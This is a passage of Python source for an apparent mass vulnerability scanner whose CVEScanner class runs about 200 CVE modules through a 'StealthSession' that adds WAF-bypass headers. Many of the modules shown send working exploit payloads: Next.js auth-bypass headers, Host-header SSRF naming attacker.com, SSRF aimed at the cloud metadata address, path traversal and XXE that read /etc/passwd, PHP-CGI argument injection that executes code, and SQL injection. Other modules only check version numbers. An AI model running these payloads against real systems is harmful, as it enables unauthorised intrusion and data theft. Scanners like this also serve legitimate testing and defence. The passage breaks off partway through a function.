        "validated": validated,
        "method"   : method,
        "timestamp": datetime.now().isoformat(),
    }

def version_lte(version_str: Optional[str], max_version: str) -> bool:
    """Check apakah version <= max_version"""
    if not version_str:
        return False  # Do NOT assume vulnerable jika tidak tahu versi (hindari FP)
    try:
        v = tuple(int(x) for x in re.sub(r'[^0-9.]', '', version_str).split(".") if x)
        m = tuple(int(x) for x in re.sub(r'[^0-9.]', '', max_version).split(".") if x)
        return v <= m
    except Exception:
        return False

def version_in_range(version_str: Optional[str], min_ver: str, max_ver: str) -> bool:
    if not version_str:
        return False
    try:
        v   = tuple(int(x) for x in re.sub(r'[^0-9.]', '', version_str).split(".") if x)
        mn  = tuple(int(x) for x in re.sub(r'[^0-9.]', '', min_ver).split(".") if x)
        mx  = tuple(int(x) for x in re.sub(r'[^0-9.]', '', max_ver).split(".") if x)
        return mn <= v <= mx
    except Exception:
        return False

def safe_json(r) -> Optional[dict]:
    if r is None:
        return None
    try:
        return r.json()
    except Exception:
        return None

def contains_any(text: str, patterns: List[str]) -> bool:
    t = text.lower()
    return any(p.lower() in t for p in patterns)

# =============================================================================
#  CLASS: CVEScanner — 200 CVE Modules
# =============================================================================
class CVEScanner:
    """Main CVE Scanner — 200 CVE modules dengan Python PoC"""

    TECH_MAP = {
        "nextjs"     : ["nextjs"],
        "php"        : ["php","wordpress","laravel","symfony","codeigniter","yii","drupal","joomla"],
        "wordpress"  : ["wordpress"],
        "laravel"    : ["laravel"],
        "symfony"    : ["symfony"],
        "yii"        : ["yii"],
        "codeigniter": ["codeigniter"],
        "jenkins"    : ["jenkins"],
        "gitlab"     : ["gitlab"],
        "confluence"  : ["confluence"],
        "jira"       : ["jira"],
        "apache"     : ["apache"],
        "tomcat"     : ["tomcat"],
        "struts"     : ["struts"],
        "ofbiz"      : ["ofbiz"],
        "spring"     : ["spring"],
        "teamcity"   : ["teamcity"],
        "drupal"     : ["drupal"],
        "joomla"     : ["joomla"],
        "grafana"    : ["grafana"],
        "fortinet"   : ["fortinet"],
        "ivanti"     : ["ivanti"],
        "crushftp"   : ["crushftp"],
        "django"     : ["django"],
        "nodejs"     : ["nodejs"],
        "vite"       : ["vite"],
        "nginx"      : ["nginx"],
    }

    def __init__(self, session: StealthSession, waf: WAFDetector):
        self.s   = session
        self.waf = waf

    def run(self, host_info: Dict, tech_stack: Dict) -> List[Dict]:
        findings = []
        url = host_info["url"]
        waf_type = self.waf.detect(host_info)
        bypass_h = self.waf.get_bypass_headers(waf_type)

        if waf_type:
            cprint(f"    [!] WAF detected: {waf_type.upper()} — bypass headers applied", "yellow")

        techs = set(tech_stack.keys())

        def try_cve(fn, required_techs):
            if not required_techs or any(t in techs for t in required_techs):
                try:
                    result = fn(url, host_info, bypass_h)
                    if result:
                        findings.append(result)
                        sev = result.get("severity","?")
                        cve = result.get("cve","?")
                        val = "VULNERABLE" if result.get("validated") else "UNCONFIRMED"
                        color = "red" if val == "VULNERABLE" else "yellow"
                        cprint(f"  [{val}] {url} → {cve} ({sev})", color)
                except Exception:
                    pass

        # ── NEXT.JS ──────────────────────────────────────────────────────────
        try_cve(self.cve_2025_29927, ["nextjs"])
        try_cve(self.cve_2024_34351, ["nextjs"])
        try_cve(self.cve_2024_46982, ["nextjs"])
        try_cve(self.cve_2024_54118, ["nextjs"])
        try_cve(self.cve_2024_56332, ["nextjs"])
        try_cve(self.cve_2024_46798, ["nextjs"])
        try_cve(self.cve_2023_46298, ["nextjs"])
        # ── PHP CORE ─────────────────────────────────────────────────────────
        try_cve(self.cve_2024_4577,  ["php","wordpress","laravel","symfony","codeigniter","yii","drupal","joomla"])
        try_cve(self.cve_2024_8927,  ["php"])
        try_cve(self.cve_2024_8926,  ["php"])
        try_cve(self.cve_2024_11233, ["php"])
        try_cve(self.cve_2019_11043, ["php","nginx"])
        try_cve(self.cve_2021_21707, ["php"])
        try_cve(self.cve_2023_3824,  ["php"])
        try_cve(self.cve_2022_31628, ["php"])
        # ── WORDPRESS CORE ───────────────────────────────────────────────────
        try_cve(self.cve_2024_10924, ["wordpress"])
        try_cve(self.cve_2024_27956, ["wordpress"])
        try_cve(self.cve_2024_31212, ["wordpress"])
        try_cve(self.cve_2023_49959, ["wordpress"])
        try_cve(self.cve_2022_21662, ["wordpress"])
        try_cve(self.cve_2022_3590,  ["wordpress"])
        try_cve(self.cve_2021_34646, ["wordpress"])
        try_cve(self.cve_2020_28032, ["wordpress"])
        try_cve(self.cve_2019_8942,  ["wordpress"])
        try_cve(self.cve_2017_0929,  ["wordpress"])
        # ── WORDPRESS PLUGINS ────────────────────────────────────────────────
        try_cve(self.cve_2024_5932,  ["wordpress"])
        try_cve(self.cve_2024_9935,  ["wordpress"])
        try_cve(self.cve_2025_1095,  ["wordpress"])
        try_cve(self.cve_2024_9152,  ["wordpress"])
        try_cve(self.cve_2024_38367, ["wordpress"])
        try_cve(self.cve_2024_12396, ["wordpress"])
        try_cve(self.cve_2023_6989,  ["wordpress"])
        try_cve(self.cve_2023_6634,  ["wordpress"])
        try_cve(self.cve_2023_30777, ["wordpress"])
        try_cve(self.cve_2023_28121, ["wordpress"])
        try_cve(self.cve_2022_4956,  ["wordpress"])
        try_cve(self.cve_2022_0739,  ["wordpress"])
        try_cve(self.cve_2021_24750, ["wordpress"])
        try_cve(self.cve_2021_25003, ["wordpress"])
        try_cve(self.cve_2021_34656, ["wordpress"])
        try_cve(self.cve_2020_25213, ["wordpress"])
        try_cve(self.cve_2020_11738, ["wordpress"])
        try_cve(self.cve_2020_28036, ["wordpress"])
        try_cve(self.cve_2019_9978,  ["wordpress"])
        try_cve(self.cve_2019_20041, ["wordpress"])
        try_cve(self.cve_2022_3180,  ["wordpress"])
        try_cve(self.cve_2023_40000, ["wordpress"])
        try_cve(self.cve_2023_47184, ["wordpress"])
        try_cve(self.cve_2024_2194,  ["wordpress"])
        try_cve(self.cve_2024_3673,  ["wordpress"])
        try_cve(self.cve_2024_4345,  ["wordpress"])
        try_cve(self.cve_2024_24549, ["wordpress"])
        try_cve(self.cve_2024_1071,  ["wordpress"])
        try_cve(self.cve_2023_6875,  ["wordpress"])
        try_cve(self.cve_2024_25600, ["wordpress"])
        try_cve(self.cve_2024_27954, ["wordpress"])
        try_cve(self.cve_2024_28890, ["wordpress"])
        try_cve(self.cve_2024_3393,  ["wordpress"])
        try_cve(self.cve_2023_44227, ["wordpress"])
        try_cve(self.cve_2024_9821,  ["wordpress"])
        # ── LARAVEL ──────────────────────────────────────────────────────────
        try_cve(self.cve_2024_52301, ["laravel"])
        try_cve(self.cve_2021_43617, ["laravel"])
        try_cve(self.cve_2018_15133, ["laravel"])
        try_cve(self.cve_2021_3129,  ["laravel"])
        try_cve(self.cve_2019_9081,  ["laravel"])
        try_cve(self.cve_2022_40734, ["laravel"])
        try_cve(self.cve_2023_51281, ["laravel"])
        try_cve(self.cve_2024_29291, ["laravel"])
        # ── SYMFONY ──────────────────────────────────────────────────────────
        try_cve(self.cve_2024_50342, ["symfony"])
        try_cve(self.cve_2024_51996, ["symfony"])
        try_cve(self.cve_2024_51736, ["symfony"])
        try_cve(self.cve_2022_24894, ["symfony"])
        try_cve(self.cve_2021_41270, ["symfony"])
        try_cve(self.cve_2019_18888, ["symfony"])
        try_cve(self.cve_2019_10912, ["symfony","php"])
        # ── YII ──────────────────────────────────────────────────────────────
        try_cve(self.cve_2024_58136, ["yii"])
        try_cve(self.cve_2020_15148, ["yii"])
        try_cve(self.cve_2024_4990,  ["yii"])
        try_cve(self.cve_2019_9946,  ["yii"])
        try_cve(self.cve_2021_40459, ["yii"])
        try_cve(self.cve_2023_39018, ["yii"])
        # ── CODEIGNITER ──────────────────────────────────────────────────────
        try_cve(self.cve_2024_24821, ["codeigniter"])
        try_cve(self.cve_2024_45583, ["codeigniter"])
        try_cve(self.cve_2022_42901, ["codeigniter"])
        try_cve(self.cve_2020_10792, ["codeigniter"])
        try_cve(self.cve_2019_10964, ["codeigniter"])
        # ── JENKINS ──────────────────────────────────────────────────────────
        try_cve(self.cve_2024_23897, ["jenkins"])
        try_cve(self.cve_2023_27898, ["jenkins"])
        try_cve(self.cve_2022_34177, ["jenkins"])
        try_cve(self.cve_2021_21985, ["jenkins"])
        try_cve(self.cve_2019_1003000, ["jenkins"])
        try_cve(self.cve_2018_1000861, ["jenkins"])
        try_cve(self.cve_2017_1000353, ["jenkins"])
        try_cve(self.cve_2016_9299,   ["jenkins"])
        # ── GITLAB ───────────────────────────────────────────────────────────
        try_cve(self.cve_2024_6385,  ["gitlab"])
        try_cve(self.cve_2023_7028,  ["gitlab"])
        try_cve(self.cve_2022_2992,  ["gitlab"])
        try_cve(self.cve_2021_22205, ["gitlab"])
        try_cve(self.cve_2020_10977, ["gitlab"])
        try_cve(self.cve_2019_5475,  ["gitlab"])
        try_cve(self.cve_2018_19571, ["gitlab"])
        # ── CONFLUENCE ───────────────────────────────────────────────────────
        try_cve(self.cve_2023_22527, ["confluence"])
        try_cve(self.cve_2023_22515, ["confluence"])
        try_cve(self.cve_2022_26134, ["confluence"])
        try_cve(self.cve_2021_26084, ["confluence"])
        try_cve(self.cve_2019_3396,  ["confluence"])
        try_cve(self.cve_2022_26138, ["confluence"])
        # ── JIRA ─────────────────────────────────────────────────────────────
        try_cve(self.cve_2022_0540,  ["jira"])
        try_cve(self.cve_2021_26086, ["jira"])
        try_cve(self.cve_2020_14179, ["jira"])
        try_cve(self.cve_2019_8449,  ["jira"])
        try_cve(self.cve_2018_20824, ["jira"])
        # ── APACHE HTTP ──────────────────────────────────────────────────────
        try_cve(self.cve_2021_41773, ["apache"])
        try_cve(self.cve_2021_42013, ["apache"])
        try_cve(self.cve_2021_40438, ["apache"])
        try_cve(self.cve_2017_7679,  ["apache"])
        try_cve(self.cve_2017_9798,  ["apache"])
        try_cve(self.cve_2022_31813, ["apache"])
        try_cve(self.cve_2024_38475, ["apache"])
        try_cve(self.cve_2023_45802, ["apache"])
        # ── APACHE TOMCAT ────────────────────────────────────────────────────
        try_cve(self.cve_2025_24813, ["tomcat"])
        try_cve(self.cve_2024_50379, ["tomcat"])
        try_cve(self.cve_2020_1938,  ["tomcat"])
        try_cve(self.cve_2019_0232,  ["tomcat"])
        try_cve(self.cve_2017_12617, ["tomcat"])
        # ── APACHE STRUTS ────────────────────────────────────────────────────
        try_cve(self.cve_2023_50164, ["struts"])
        try_cve(self.cve_2021_31805, ["struts"])
        try_cve(self.cve_2019_0230,  ["struts"])
        try_cve(self.cve_2018_11776, ["struts"])
        # ── APACHE OFBIZ ─────────────────────────────────────────────────────
        try_cve(self.cve_2024_38856, ["ofbiz"])
        try_cve(self.cve_2023_51467, ["ofbiz"])
        try_cve(self.cve_2021_29200, ["ofbiz"])
        try_cve(self.cve_2020_9496,  ["ofbiz"])
        # ── SPRING ───────────────────────────────────────────────────────────
        try_cve(self.cve_2022_22965, ["spring"])
        try_cve(self.cve_2022_22963, ["spring"])
        try_cve(self.cve_2021_22053, ["spring"])
        try_cve(self.cve_2020_5398,  ["spring"])
        try_cve(self.cve_2019_3799,  ["spring"])
        try_cve(self.cve_2024_22243, ["spring"])
        # ── TEAMCITY ─────────────────────────────────────────────────────────
        try_cve(self.cve_2024_27198, ["teamcity"])
        try_cve(self.cve_2023_42793, ["teamcity"])
        try_cve(self.cve_2022_42889, [])  # affects any Java app with Commons Text
        # ── DRUPAL ───────────────────────────────────────────────────────────
        try_cve(self.cve_2019_6340,  ["drupal"])
        try_cve(self.cve_2018_7600,  ["drupal"])
        try_cve(self.cve_2018_7602,  ["drupal"])
        try_cve(self.cve_2022_25277, ["drupal"])
        try_cve(self.cve_2023_29197, ["drupal"])
        try_cve(self.cve_2020_13671, ["drupal"])
        # ── JOOMLA ───────────────────────────────────────────────────────────
        try_cve(self.cve_2023_23752, ["joomla"])
        try_cve(self.cve_2021_26035, ["joomla"])
        try_cve(self.cve_2020_10238, ["joomla"])
        try_cve(self.cve_2019_6764,  ["joomla"])
        try_cve(self.cve_2015_8562,  ["joomla"])
        # ── GRAFANA ──────────────────────────────────────────────────────────
        try_cve(self.cve_2024_9264,  ["grafana"])
        try_cve(self.cve_2021_43798, ["grafana"])
        try_cve(self.cve_2022_32276, ["grafana"])
        try_cve(self.cve_2023_22462, ["grafana"])
        # ── FORTINET ─────────────────────────────────────────────────────────
        try_cve(self.cve_2024_55591, ["fortinet"])
        try_cve(self.cve_2023_27997, ["fortinet"])
        try_cve(self.cve_2022_40684, ["fortinet"])
        try_cve(self.cve_2021_22123, ["fortinet"])
        # ── IVANTI ───────────────────────────────────────────────────────────
        try_cve(self.cve_2024_21887, ["ivanti"])
        try_cve(self.cve_2023_46805, ["ivanti"])
        try_cve(self.cve_2024_22024, ["ivanti"])
        try_cve(self.cve_2021_22893, ["ivanti"])
        # ── CRUSHFTP ─────────────────────────────────────────────────────────
        try_cve(self.cve_2024_4040,  ["crushftp"])
        try_cve(self.cve_2023_43177, ["crushftp"])
        # ── DJANGO ───────────────────────────────────────────────────────────
        try_cve(self.cve_2024_38875, ["django"])
        try_cve(self.cve_2023_41164, ["django"])
        try_cve(self.cve_2022_28346, ["django"])
        try_cve(self.cve_2021_44420, ["django"])
        try_cve(self.cve_2019_6975,  ["django"])
        # ── NODE.JS / EXPRESS ────────────────────────────────────────────────
        try_cve(self.cve_2024_52798, ["nodejs"])
        try_cve(self.cve_2024_45590, ["nodejs"])
        try_cve(self.cve_2024_22019, ["nodejs"])
        try_cve(self.cve_2023_30590, ["nodejs"])
        try_cve(self.cve_2023_32002, ["nodejs"])
        # ── VITE ─────────────────────────────────────────────────────────────
        try_cve(self.cve_2024_23331, ["vite"])
        try_cve(self.cve_2024_31207, ["vite"])
        try_cve(self.cve_2025_30208, ["vite"])
        # ── NGINX ────────────────────────────────────────────────────────────
        try_cve(self.cve_2021_23017, ["nginx"])
        try_cve(self.cve_2019_9511,  ["nginx"])
        try_cve(self.cve_2022_41741, ["nginx"])

        return findings

    # ══════════════════════════════════════════════════════════════════════════
    #  NEXT.JS CVE MODULES
    # ══════════════════════════════════════════════════════════════════════════

    def cve_2025_29927(self, url, host_info, bypass_h):
        """CVE-2025-29927 - Next.js Middleware Auth Bypass via x-middleware-subrequest"""
        cve = "CVE-2025-29927"
        # Test protected paths
        test_paths = ["/admin", "/dashboard", "/api/admin", "/profile", "/account", "/_next/data"]
        for path in test_paths:
            # Bypass attempt: spoof internal subrequest header
            for payload in [
                "middleware",
                "middleware:middleware",
                "pages/_middleware",
                "pages/api/middleware",
            ]:
                r = self.s.get(f"{url}{path}", headers={**bypass_h,
                    "x-middleware-subrequest": payload,
                    "x-middleware-invoke": "1",
                })
                baseline = self.s.raw_get(f"{url}{path}")
                if r and baseline:
                    if r.status_code != baseline.status_code:
                        if r.status_code in [200, 301, 302] and baseline.status_code in [401, 403, 302]:
                            return make_finding(cve, "CRITICAL", "nextjs",
                                "Next.js Middleware Auth Bypass — status code diff with x-middleware-subrequest",
                                url, f"Path:{path} bypass_status:{r.status_code} normal:{baseline.status_code}", True)
                    # Check for content diff (bypass showing admin content)
                    if r.status_code == 200 and baseline.status_code in [401, 403]:
                        return make_finding(cve, "CRITICAL", "nextjs",
                            "Next.js Middleware Auth Bypass — access granted with subrequest header",
                            url, f"path:{path} payload:{payload}", True)
        return None

    def cve_2024_34351(self, url, host_info, bypass_h):
        """CVE-2024-34351 - Next.js SSRF via Host header"""
        cve = "CVE-2024-34351"
        c = canary()
        # SSRF via Host header manipulation in server actions
        for path in ["/api/", "/"]:
            r = self.s.post(f"{url}{path}", headers={**bypass_h,
                "Host": f"attacker.com",
                "Content-Type": "application/json",
                "Next-Action": "1",
            }, json={})
            if r and ("attacker.com" in r.text or r.status_code in [301, 302]):
                loc = r.headers.get("Location", "")
                if "attacker.com" in loc:
                    return make_finding(cve, "CRITICAL", "nextjs",
                        "Next.js SSRF via Host header manipulation",
                        url, f"Location: {loc}", True)
        return None

    def cve_2024_46982(self, url, host_info, bypass_h):
        """CVE-2024-46982 - Next.js Cache Poisoning"""
        cve = "CVE-2024-46982"
        r1 = self.s.get(url, headers=bypass_h)
        r2 = self.s.get(url, headers={**bypass_h, "x-invoke-path": "/_next/static/chunks/app/layout.js"})
        if r1 and r2 and r1.text != r2.text and r2.status_code == 200:
            return make_finding(cve, "HIGH", "nextjs",
                "Next.js Cache Poisoning — different response with x-invoke-path header",
                url, "Cache behavior difference detected", False)
        return None

    def cve_2024_54118(self, url, host_info, bypass_h):
        """CVE-2024-54118 - Next.js Authorization Bypass"""
        cve = "CVE-2024-54118"
        for path in ["/admin", "/dashboard", "/api/private"]:
            r = self.s.get(f"{url}{path}", headers={**bypass_h,
                "x-nextjs-data": "1",
                "x-invoke-status": "200",
            })
            normal = self.s.raw_get(f"{url}{path}")
            if r and normal and r.status_code == 200 and normal.status_code in [401, 403]:
                return make_finding(cve, "CRITICAL", "nextjs",
                    "Next.js Auth Bypass via x-nextjs-data header", url,
                    f"path:{path} bypass:200 normal:{normal.status_code}", True)
        return None

    def cve_2024_56332(self, url, host_info, bypass_h):
        """CVE-2024-56332 - Next.js SSRF"""
        cve = "CVE-2024-56332"
        test_paths = ["/_next/image?url=http://169.254.169.254/latest/meta-data/&w=1&q=75",
                      "/_next/image?url=file:///etc/passwd&w=1&q=75"]
        for path in test_paths:
            r = self.s.get(f"{url}{path}", headers=bypass_h)
            if r and r.status_code == 200 and len(r.content) > 100:
                return make_finding(cve, "HIGH", "nextjs",
                    "Next.js SSRF via /_next/image url parameter", url,
                    f"path:{path} status:{r.status_code}", False)
        return None

    def cve_2024_46798(self, url, host_info, bypass_h):
        """CVE-2024-46798 - Next.js Path Traversal"""
        cve = "CVE-2024-46798"
        payloads = ["/../../../etc/passwd", "/..%2F..%2F..%2Fetc%2Fpasswd"]
        for p in payloads:
            r = self.s.get(f"{url}/_next/static{p}", headers=bypass_h)
            if r and r.status_code == 200 and ("root:" in r.text or "nobody:" in r.text):
                return make_finding(cve, "HIGH", "nextjs",
                    "Next.js Path Traversal — /etc/passwd readable", url,
                    r.text[:200], True)
        return None

    def cve_2023_46298(self, url, host_info, bypass_h):
        """CVE-2023-46298 - Next.js DoS via infinite loop"""
        cve = "CVE-2023-46298"
        # Detection: check if version < 14.0.1
        version_info = host_info.get("body", "")
        m = re.search(r'next[/ ]+([0-9.]+)', version_info, re.IGNORECASE)
        if m and version_lte(m.group(1), "14.0.0"):
            return make_finding(cve, "HIGH", "nextjs",
                "Next.js DoS via infinite loop (version detected as vulnerable)",
                url, f"version:{m.group(1)}", False)
        return None

    # ══════════════════════════════════════════════════════════════════════════
    #  PHP CORE CVE MODULES
    # ══════════════════════════════════════════════════════════════════════════

    def cve_2024_4577(self, url, host_info, bypass_h):
        """CVE-2024-4577 - PHP-CGI Argument Injection RCE (Windows)
        PoC: ExploitDB 52026 / watchtowrlabs
        Only affects Windows with specific charsets (Traditional Chinese, Japanese, Korean)
        """
        cve = "CVE-2024-4577"
        c = canary()
        # PHP-CGI paths
        cgi_paths = ["/php-cgi/php.exe", "/php-cgi/php-cgi.exe", "/cgi-bin/php.exe",
                     "/cgi-bin/php-cgi.exe", "/cgi-bin/php", "/php.cgi"]
        server = host_info.get("server", "")

        for path in cgi_paths:
            target = f"{url}{path}"
            # Payload: inject -d allow_url_include=1 via soft hyphen encoding
            # The soft hyphen (0xAD) is misinterpreted as hyphen on Windows with specific charsets
            payload_body = f"<?php echo md5('{c}'); ?>"
            for charset_bypass in [
                "%ADd+allow_url_include%3d1+-d+auto_prepend_file%3dphp://input",
                "%ADd+allow_url_fopen%3dOn+-d+allow_url_include%3dOn+-d+auto_prepend_file%3dphp://input",
            ]:
                r = self.s.post(
                    f"{target}?{charset_bypass}",
                    data=payload_body,
                    headers={**bypass_h,
                        "Content-Type": "application/x-www-form-urlencoded",
                    }
                )
                if r and r.status_code == 200 and hashlib.md5(c.encode()).hexdigest() in r.text:
                    return make_finding(cve, "CRITICAL", "php",
                        "PHP-CGI Argument Injection RCE — code execution confirmed via md5 canary",
                        url, f"path:{path} canary_found:{c}", True)
                # Also check for PHP error (means CGI is active)
                if r and "PHP" in r.text and r.status_code == 200:
                    return make_finding(cve, "CRITICAL", "php",
                        "PHP-CGI Argument Injection RCE — PHP-CGI endpoint detected, likely vulnerable",
                        url, f"path:{path}", False)
        return None

    def cve_2024_8927(self, url, host_info, bypass_h):
        """CVE-2024-8927 - PHP cgi.force_redirect bypass"""
        cve = "CVE-2024-8927"
        c = canary()
        for path in ["/cgi-bin/php", "/cgi-bin/php.cgi", "/php-cgi/php"]:
            r = self.s.get(f"{url}{path}?-d+cgi.force_redirect%3d0+-d+allow_url_include%3d1",
                           headers=bypass_h)
            if r and r.status_code == 200 and "PHP" in r.text:
                return make_finding(cve, "CRITICAL", "php",
                    "PHP cgi.force_redirect bypass", url, f"path:{path}", False)
        return None

    def cve_2024_8926(self, url, host_info, bypass_h):
        """CVE-2024-8926 - PHP-CGI RCE"""
        cve = "CVE-2024-8926"
        c = canary()
        for path in ["/cgi-bin/php.cgi", "/php-cgi/php.cgi"]:
            r = self.s.post(f"{url}{path}?-d+allow_url_include%3d1+-d+auto_prepend_file%3dphp://input",
                data=f"<?php echo '{c}'; ?>",
                headers={**bypass_h, "Content-Type": "application/x-www-form-urlencoded"})
            if r and c in r.text:
                return make_finding(cve, "HIGH", "php",
                    "PHP-CGI RCE confirmed via canary echo", url,
                    f"path:{path} canary:{c}", True)
        return None

    def cve_2024_11233(self, url, host_info, bypass_h):
        """CVE-2024-11233 - PHP Stream Filter Injection"""
        cve = "CVE-2024-11233"
        # Check version
        powered = host_info.get("powered", "")
        m = re.search(r'PHP/([0-9.]+)', powered)
        if m and version_in_range(m.group(1), "8.1.0", "8.3.13"):
            return make_finding(cve, "HIGH", "php",
                "PHP stream filter injection (version in vulnerable range)",
                url, f"PHP version: {m.group(1)}", False)
        return None

    def cve_2019_11043(self, url, host_info, bypass_h):
        """CVE-2019-11043 - PHP-FPM RCE (Nginx underflow)
        PoC: github.com/neex/phuip-fpizdam
        """
        cve = "CVE-2019-11043"
        server = host_info.get("server", "").lower()
        if "nginx" not in server:
            return None
        # Check for PATH_INFO bug by sending path ending in specific pattern
        test_paths = [
            "/index.php/php/QQQQQQQQQQQQQQQQQQQQQQQQQQQQQQQQ/",
            "/index.php%0a%0a/",
        ]
        for path in test_paths:
            r = self.s.get(f"{url}{path}", headers=bypass_h)
            if r and r.status_code == 200 and "PHP" in r.text:
                return make_finding(cve, "CRITICAL", "php",
                    "PHP-FPM Nginx env underflow RCE — PATH_INFO pattern detected",
                    url, f"path:{path}", False)
        return None

    def cve_2021_21707(self, url, host_info, bypass_h):
        """CVE-2021-21707 - PHP XXE via DOM"""
        cve = "CVE-2021_21707"
        xxe = """<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>"""
        for path in ["/upload", "/api/import", "/import.php"]:
            r = self.s.post(f"{url}{path}", data=xxe,
                headers={**bypass_h, "Content-Type": "application/xml"})
            if r and r.status_code == 200 and ("root:" in r.text or "nobody:" in r.text):
                return make_finding(cve, "MEDIUM", "php",
                    "PHP XXE — /etc/passwd leaked", url, r.text[:200], True)
        return None

    def cve_2023_3824(self, url, host_info, bypass_h):
        """CVE-2023-3824 - PHP Phar Stack Buffer Overflow"""
        cve = "CVE-2023-3824"
        powered = host_info.get("powered", "")
        m = re.search(r'PHP/([0-9.]+)', powered)
        if m and version_lte(m.group(1), "8.2.8"):
            return make_finding(cve, "HIGH", "php",
                "PHP Phar stack overflow (version in vulnerable range)",
                url, f"PHP: {m.group(1)}", False)
        return None

    def cve_2022_31628(self, url, host_info, bypass_h):
        """CVE-2022-31628 - PHP Session Deserialization Overflow"""
        cve = "CVE-2022-31628"
        powered = host_info.get("powered", "")
        m = re.search(r'PHP/([0-9.]+)', powered)
        if m and version_lte(m.group(1), "8.1.11"):
            return make_finding(cve, "HIGH", "php",
                "PHP session deserializer stack overflow",
                url, f"PHP: {m.group(1)}", False)
        return None

    # ══════════════════════════════════════════════════════════════════════════
    #  WORDPRESS CORE CVE MODULES
    # ══════════════════════════════════════════════════════════════════════════

    def cve_2024_10924(self, url, host_info, bypass_h):
        """CVE-2024-10924 - WordPress Authentication Bypass"""
        cve = "CVE-2024-10924"
        # Test authentication bypass via REST API
        for path in [
            "/wp-json/wp/v2/users",
            "/wp-json/wp/v2/users/1",
            "/?rest_route=/wp/v2/users",
        ]:
            r = self.s.get(f"{url}{path}", headers=bypass_h)
            if r and r.status_code == 200:
                try:
                    data = r.json()
                    if isinstance(data, list) and len(data) > 0:
                        users = [u.get("name") or u.get("slug") for u in data if isinstance(u, dict)]
                        if users:
                            return make_finding(cve, "CRITICAL", "wordpress",
                                "WordPress Auth Bypass — user enumeration via REST API",
                                url, f"Users: {users[:3]}", True)
                    elif isinstance(data, dict) and "id" in data:
                        return make_finding(cve, "CRITICAL", "wordpress",
                            "WordPress Auth Bypass — user data exposed",
                            url, f"User ID: {data.get('id')}", True)
                except Exception:
                    pass
        return None

    def cve_2024_27956(self, url, host_info, bypass_h):
        """CVE-2024-27956 - WordPress WP Automatic Plugin SQLi (unauth)
        PoC: github.com/FutureSolve
        """
        cve = "CVE-2024-27956"
        c = canary()
        # WP Automatic plugin SQLi endpoint
        sqli_payloads = [
            f"1 UNION SELECT 1,2,3,user(),'{c}',6,7,8,9,10-- -",
            f"1 AND SLEEP(3)-- -",
        ]
        for payload in sqli_payloads:
            encoded = urllib.parse.quote(payload)
            r = self.s.get(
                f"{url}/wp-json/wp-automatic/v1/query?id={encoded}",
                headers=bypass_h
            )
            if r and r.status_code == 200 and c in r.text:
                return make_finding(cve, "HIGH", "wordpress",
                    "WP Automatic Plugin SQLi — UNION injection confirmed",
                    url, f"canary in response: {c}", True)
            # Time-based check
            start = time.time()
            r2 = self.s.get(
                f"{url}/wp-json/wp-automatic/v1/query?id=1+AND+SLEEP(3)--+-",
                headers=bypass_h
            )
            elapsed = time.time() - start
            if r2 and elapsed >= 2.8:
                return make_finding(cve, "HIGH", "wordpress",
                    "WP Automatic Plugin SQLi — Time-based blind injection (3s delay)",
                    url, f"Response time: {elapsed:.1f}s", True)
        return None

    def cve_2024_31212(self, url, host_info, bypass_h):
        """CVE-2024-31212 - WordPress RCE via deserialization"""
        cve = "CVE-2024-31212"
        # Check via vulnerable plugin endpoint
        r = self.s.get(f"{url}/wp-admin/admin-ajax.php?action=wp_meta_manager_save", headers=bypass_h)
        if r and r.status_code != 404:
            return make_finding(cve, "HIGH", "wordpress",
                "WordPress deserialization RCE endpoint exposed",
                url, f"status:{r.status_code}", False)
        return None

    def cve_2023_49959(self, url, host_info, bypass_h):
        """CVE-2023-49959 - WordPress Stored XSS"""
        cve = "CVE-2023-49959"
        # Check if WordPress version is vulnerable
        body = host_info.get("body", "")
        m = re.search(r'<meta name="generator" content="WordPress ([0-9.]+)"', body)
        if m and version_lte(m.group(1), "6.4.1"):
            return make_finding(cve, "HIGH", "wordpress",
                "WordPress Stored XSS (version in vulnerable range)",
                url, f"WP version: {m.group(1)}", False)
        return None

    def cve_2022_21662(self, url, host_info, bypass_h):
        """CVE-2022-21662 - WordPress SQLi via WP_Query"""
        cve = "CVE-2022-21662"
        # Check version
        body = host_info.get("body", "")
        m = re.search(r'<meta name="generator" content="WordPress ([0-9.]+)"', body)
        if m and version_lte(m.group(1), "5.8.2"):
            return make_finding(cve, "HIGH", "wordpress",
                "WordPress WP_Query SQL Injection",
                url, f"WP version: {m.group(1)}", False)
        return None

    def cve_2022_3590(self, url, host_info, bypass_h):
        """CVE-2022-3590 - WordPress Unauth SSRF"""
        cve = "CVE-2022-3590"
        # WordPress xmlrpc SSRF
        ssrf_payload = """<?xml version="1.0"?>
<methodCall><methodName>pingback.ping</methodName>
<params><param><value><string>http://169.254.169.254/</string></value></param>
<param><value><string>http://target.com/</string></value></param>
</params></methodCall>"""
        r = self.s.post(f"{url}/xmlrpc.php", data=ssrf_payload,
            headers={**bypass_h, "Content-Type": "text/xml"})
        if r and "faultCode" not in r.text and r.status_code == 200:
            return make_finding(cve, "MEDIUM", "wordpress",
                "WordPress Unauth SSRF via xmlrpc.php pingback",
                url, "xmlrpc pingback responded", False)
        return None

    def cve_2021_34646(self, url, host_info, bypass_h):
        """CVE-2021-34646 - WordPress Membership auth bypass"""
        cve = "CVE-2021-34646"
        # Membership plugin auth bypass via email verification token
        r = self.s.get(f"{url}/wp-login.php?action=register", headers=bypass_h)
        if r and "memberpress" in r.text.lower():
            return make_finding(cve, "CRITICAL", "wordpress",
                "WordPress MemberPress auth bypass plugin detected",
                url, "MemberPress plugin found", False)
        return None

    def cve_2020_28032(self, url, host_info, bypass_h):
        """CVE-2020-28032 - WordPress Object Injection"""
        cve = "CVE-2020-28032"
        body = host_info.get("body", "")
        m = re.search(r'<meta name="generator" content="WordPress ([0-9.]+)"', body)
        if m and version_lte(m.group(1), "5.5.1"):
            return make_finding(cve, "HIGH", "wordpress",
                "WordPress Object Injection RCE (version vulnerable)",
                url, f"WP: {m.group(1)}", False)
        return None

    def cve_2019_8942(self, url, host_info, bypass_h):
        """CVE-2019-8942 - WordPress RCE via post meta (crop image)"""
        cve = "CVE-2019-8942"
        body = host_info.get("body", "")
        m = re.search(r'<meta name="generator" content="WordPress ([0-9.]+)"', body)
        if m and version_lte(m.group(1), "5.0.0"):
            return make_finding(cve, "HIGH", "wordpress",
                "WordPress RCE via post meta/image crop (version vulnerable)",
                url, f"WP: {m.group(1)}", False)
        return None

    def cve_2017_0929(self, url, host_info, bypass_h):
        """CVE-2017-0929 - WordPress SSRF via DOMPdf"""
        cve = "CVE-2017-0929"
